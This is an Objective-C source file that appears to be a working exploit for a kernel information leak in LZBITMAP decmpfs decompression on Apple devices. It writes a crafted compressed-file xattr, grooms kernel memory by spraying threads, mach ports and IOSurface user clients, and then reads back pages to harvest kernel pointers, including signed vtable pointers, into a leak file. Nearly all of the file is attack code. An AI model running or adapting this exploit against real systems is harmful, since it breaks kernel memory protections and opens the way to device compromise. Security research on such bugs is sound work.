#import <Foundation/Foundation.h>

#include <errno.h>
#include <fcntl.h>
#include <IOKit/IOKitLib.h>
#include <mach/mach.h>
#include <pthread.h>
#include <sched.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <time.h>
#include <unistd.h>

#import "lzbitmap_probe.h"

#define LZ_PAGE        65536u
#define LZ_HEADER_LEN  370u
#define LZ_XATTR_NAME  "com.apple.decmpfs"
#ifndef UF_COMPRESSED
#define UF_COMPRESSED  0x20
#endif

static NSString *LZDocsDir(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    return docs.firstObject ?: NSTemporaryDirectory();
}

static void put24(uint8_t *d, uint32_t v) {
    d[0] = (uint8_t)v;
    d[1] = (uint8_t)(v >> 8);
    d[2] = (uint8_t)(v >> 16);
}

// One LZBITMAP chunk: 4096 all-copy blocks (32 KiB) at period 0.
// Layout follows the public CVE-2026-113910 PoC.
static void lz_chunk(uint8_t *c) {
    put24(c + 0, 172);          // chunk length
    put24(c + 3, 32768);        // decoded length
    put24(c + 6, 15);           // literals end: none
    put24(c + 9, 16);           // periods end: one byte, period 0
    put24(c + 12, 17);          // bitmaps end: one byte, 0x00 (all copies)
    memset(c + 17, 0xff, 138);  // control nibbles, low nibble first
    c[17] = 0x31;               // block 0 sets period 0, block 1 uses footer slot 0
    c[154] = 0xbf;              // repeated 4 + 15*272 + 11 = 4095 times
}

static void LZLog(FILE *fp, NSString *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);

    time_t now = time(NULL);
    struct tm tmv;
    localtime_r(&now, &tmv);
    char ts[32];
    strftime(ts, sizeof(ts), "%H:%M:%S", &tmv);

    if (fp) {
        fprintf(fp, "[%s] %s\n", ts, s.UTF8String);
        fflush(fp);
    }
    NSLog(@"[lzbitmap] %@", s);
}

static int looksLikeKernelPointer(uint64_t q) {
    if (q == 0 || q == ~0ULL) return 0;
    // Canonical arm64e kernel space: 0xfffffff0_00000000 .. 0xffffffff_ffffffff,
    // plus the 0xfffffe... exception/SPTM range.
    if ((q >> 48) == 0xffffULL) return 1;
    return 0;
}

// Create all threads first, let each take a syscall (allocating a 16 KiB
// kernel stack), then release them together.  Sequential create/join would
// just recycle the same cached stack; the barrier makes the simultaneous
// exits overflow the stack cache and return pages to the page pool.
static volatile int gLZSprayGo = 0;

static void *lz_spray_thread(void *arg) {
    volatile pid_t p = getpid();
    volatile uint32_t pid = (uint32_t)p;
    (void)pid;
    while (!gLZSprayGo) {
        sched_yield();
    }
    return NULL;
}

static int lz_spray_threads(int n) {
    pthread_t *tids = calloc((size_t)n, sizeof(pthread_t));
    if (!tids) return 0;
    gLZSprayGo = 0;
    int got = 0;
    for (int i = 0; i < n; i++) {
        if (pthread_create(&tids[got], NULL, lz_spray_thread, NULL) == 0) {
            got++;
        }
    }
    usleep(50000);
    gLZSprayGo = 1;
    for (int i = 0; i < got; i++) {
        pthread_join(tids[i], NULL);
    }
    free(tids);
    return got;
}

// Churn the ipc.port zone and the per-space port-name entry table.
static void lz_spray_ports(int n) {
    mach_port_t *ports = calloc((size_t)n, sizeof(mach_port_t));
    if (!ports) return;
    int got = 0;
    for (int i = 0; i < n; i++) {
        mach_port_t p = MACH_PORT_NULL;
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p) == KERN_SUCCESS) {
            ports[got++] = p;
        }
    }
    for (int i = 0; i < got; i++) {
        mach_port_destroy(mach_task_self(), ports[i]);
    }
    free(ports);
}

// Open/close IOSurfaceRootUserClient objects.  Each object is 0x148 bytes and
// its first qword is a PAC-signed kext vtable pointer; freeing a slab page and
// recycling it into the decmpfs output page leaks that pointer.
static io_service_t gLZSurfaceSvc = 0;

static io_service_t lz_surface_service(void) {
    if (gLZSurfaceSvc) return gLZSurfaceSvc;
    CFMutableDictionaryRef m = IOServiceMatching("IOSurfaceRoot");
    if (!m) return 0;
    io_iterator_t it = 0;
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS || !it) {
        return 0;
    }
    io_object_t o, first = 0;
    while ((o = IOIteratorNext(it))) {
        if (!first) first = o; else IOObjectRelease(o);
    }
    IOObjectRelease(it);
    gLZSurfaceSvc = first;
    return first;
}

static int lz_spray_surfaces(int n) {
    io_service_t svc = lz_surface_service();
    if (!svc) return 0;
    int total = 0;
    io_connect_t conns[64];
    for (int base = 0; base < n; base += 64) {
        int batch = n - base;
        if (batch > 64) batch = 64;
        int got = 0;
        for (int i = 0; i < batch; i++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &c) == KERN_SUCCESS) {
                conns[got++] = c;
            }
        }
        for (int i = 0; i < got; i++) {
            IOServiceClose(conns[i]);
        }
        total += got;
    }
    return total;
}

static unsigned summarizePage(FILE *log, const uint8_t *p, int index, size_t *outNonzero) {
    size_t nonzero = 0;
    unsigned kptr = 0;
    uint64_t firstPtr[16];
    int nFirst = 0;

    for (size_t i = 0; i < LZ_PAGE; i++) {
        if (p[i]) nonzero++;
    }
    for (size_t i = 0; i + 8 <= LZ_PAGE; i += 8) {
        uint64_t q;
        memcpy(&q, p + i, 8);
        if (looksLikeKernelPointer(q)) {
            kptr++;
            if (nFirst < 16) {
                BOOL dup = NO;
                for (int k = 0; k < nFirst; k++) {
                    if (firstPtr[k] == q) { dup = YES; break; }
                }
                if (!dup) firstPtr[nFirst++] = q;
            }
        }
    }

    LZLog(log, @"page %d: nonzero=%zu/%u kernel-like-qwords=%u", index, nonzero, LZ_PAGE, kptr);
    for (int k = 0; k < nFirst; k++) {
        LZLog(log, @"  ptr[%d] = 0x%016llx", k, (unsigned long long)firstPtr[k]);
    }
    // First 128 bytes, 16 per line.
    for (int row = 0; row < 8; row++) {
        char line[3 * 16 + 1];
        for (int col = 0; col < 16; col++) {
            snprintf(line + col * 3, 4, "%02x ", p[row * 16 + col]);
        }
        LZLog(log, @"  %04x: %s", row * 16, line);
    }
    if (outNonzero) *outNonzero = nonzero;
    return kptr;
}

int run_lzbitmap_probe(int loops) {
    if (loops <= 0) loops = 64;
    if (loops > 256) loops = 256;

    NSString *dir = LZDocsDir();
    NSString *target = [dir stringByAppendingPathComponent:@"lzbitmap_target.bin"];
    NSString *leakPath = [dir stringByAppendingPathComponent:@"lzbitmap_leak.bin"];
    NSString *logPath = [dir stringByAppendingPathComponent:@"lzbitmap.log"];
    NSString *lastPath = [dir stringByAppendingPathComponent:@"lzbitmap_last.txt"];

    FILE *log = fopen(logPath.UTF8String, "a");
    FILE *last = fopen(lastPath.UTF8String, "w");
    FILE *leak = fopen(leakPath.UTF8String, "wb");

    LZLog(log, @"start: loops=%d page=%u", loops, LZ_PAGE);
    if (!leak) {
        LZLog(log, @"fopen(%@) failed: %s", leakPath.lastPathComponent, strerror(errno));
        if (log) fclose(log);
        if (last) fclose(last);
        return -errno;
    }
    if (last) {
        fprintf(last, "CVE-2026-113910 LZBITMAP leak\nloops=%d\n", loops);
        fflush(last);
    }

    uint8_t hdr[LZ_HEADER_LEN] = {
        'f', 'p', 'm', 'c',        // decmpfs magic, little-endian "cmpf"
        13, 0, 0, 0,               // compression type 13 = LZBITMAP (xattr)
        0, 0, 1, 0, 0, 0, 0, 0,    // uncompressed_size = 65536
        'Z', 'B', 'M', 9           // LZBITMAP stream header
    };
    lz_chunk(hdr + 20);
    lz_chunk(hdr + 192);
    put24(hdr + 364, 6);           // terminator

    int surf = lz_spray_surfaces(512);
    int thr = lz_spray_threads(384);
    lz_spray_ports(2048);
    lz_spray_surfaces(128);
    LZLog(log, @"spray done: surfaces=%d threads=%d ports=2048", surf, thr);

    uint8_t *page = malloc(LZ_PAGE);
    if (!page) {
        LZLog(log, @"malloc page failed");
        fclose(leak);
        if (log) fclose(log);
        if (last) fclose(last);
        return -ENOMEM;
    }

    int rc = 0;
    size_t totalLeaked = 0;
    unsigned totalKPtr = 0;
    size_t totalNonzero = 0;

    for (int i = 0; i < loops; i++) {
        if (i > 0 && (i % 16) == 0) {
            LZLog(log, @"re-spray at loop %d", i);
            lz_spray_threads(128);
            lz_spray_ports(512);
            lz_spray_surfaces(128);
        }
        @autoreleasepool {
            unlink(target.UTF8String);
            int fd = open(target.UTF8String, O_CREAT | O_TRUNC | O_RDWR, 0644);
            if (fd < 0) {
                LZLog(log, @"loop %d: open failed: %s", i, strerror(errno));
                rc = -errno;
                break;
            }

            // fsetxattr/fchflags first: some sandboxes permit the fd variants
            // while rejecting the path-based calls.
            int sr = fsetxattr(fd, LZ_XATTR_NAME, hdr, sizeof(hdr), 0, 0);
            int se = errno;
            if (sr != 0) {
                sr = setxattr(target.UTF8String, LZ_XATTR_NAME, hdr, sizeof(hdr), 0, XATTR_NOFOLLOW);
                se = errno;
            }
            int cr = fchflags(fd, UF_COMPRESSED);
            int ce = errno;
            if (cr != 0) {
                cr = chflags(target.UTF8String, UF_COMPRESSED);
                ce = errno;
            }
            close(fd);
            if (i == 0 || sr || cr) {
                LZLog(log, @"loop %d: setxattr=%d errno=%d chflags=%d errno=%d",
                      i, sr, sr ? se : 0, cr, cr ? ce : 0);
            }
            if (sr || cr) {
                rc = sr ? -se : -ce;
                unlink(target.UTF8String);
                break;
            }

            fd = open(target.UTF8String, O_RDONLY);
            if (fd < 0) {
                LZLog(log, @"loop %d: reopen failed: %s", i, strerror(errno));
                rc = -errno;
                break;
            }

            struct stat st;
            if (fstat(fd, &st) == 0 && i == 0) {
                LZLog(log, @"loop %d: st_size=%lld st_flags=0x%x", i, (long long)st.st_size, st.st_flags);
            }

            void *m = mmap(NULL, LZ_PAGE, PROT_READ, MAP_SHARED, fd, 0);
            if (m == MAP_FAILED) {
                int me = errno;
                LZLog(log, @"loop %d: mmap failed: %s; falling back to read()", i, strerror(me));
                ssize_t got = read(fd, page, LZ_PAGE);
                if (got < 0) {
                    LZLog(log, @"loop %d: read failed: %s", i, strerror(errno));
                    rc = -errno;
                    close(fd);
                    unlink(target.UTF8String);
                    break;
                }
                if (got < (ssize_t)LZ_PAGE) {
                    memset(page + got, 0, LZ_PAGE - (size_t)got);
                }
                LZLog(log, @"loop %d: read() returned %zd", i, got);
            } else {
                memcpy(page, m, LZ_PAGE);   // page-in triggers the kernel decode
            }

            fwrite(page, 1, LZ_PAGE, leak);
            fflush(leak);
            totalLeaked += LZ_PAGE;
            size_t nz = 0;
            unsigned kp = summarizePage(log, page, i, &nz);
            totalNonzero += nz;
            totalKPtr += kp;
            if (last) {
                fprintf(last, "page %d: nonzero=%zu kernel-like-qwords=%u\n", i, nz, kp);
                fflush(last);
            }

            if (m != MAP_FAILED) {
                int mr = msync(m, LZ_PAGE, MS_INVALIDATE);
                int me = errno;
                if (mr != 0 && i == 0) {
                    LZLog(log, @"loop %d: msync(MS_INVALIDATE) failed: %s", i, strerror(me));
                }
                munmap(m, LZ_PAGE);
            }
            close(fd);
            unlink(target.UTF8String);
        }
    }

    free(page);
    fclose(leak);
    LZLog(log, @"done: leaked=%zu bytes nonzero=%zu kernel-like-qwords=%u rc=%d",
          totalLeaked, totalNonzero, totalKPtr, rc);
    if (last) {
        fprintf(last, "leaked=%zu bytes\nrc=%d\n", totalLeaked, rc);
        fclose(last);
    }
    if (log) fclose(log);
    return rc;
}
